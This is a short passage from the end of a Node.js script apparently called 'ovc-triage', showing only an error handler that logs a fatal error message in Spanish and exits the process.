  console.error('[!] Error fatal en ovc-triage:', err);
  process.exit(1);
});
